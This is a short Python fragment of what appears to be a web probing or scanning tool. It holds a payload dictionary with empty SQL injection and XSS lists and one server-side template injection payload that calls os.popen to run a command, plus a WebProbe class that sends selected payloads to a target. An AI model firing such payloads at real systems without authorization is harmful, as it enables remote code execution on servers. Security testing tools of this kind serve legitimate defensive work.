payloads = {"sqli": [], "xss": [], "ssti": ["{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}"]}
class WebProbe:
 def run(self, category, target):
  payloads = self.select_payloads(category)
  response = self._make_request(target, payloads)
  return self._analyze_response(response)
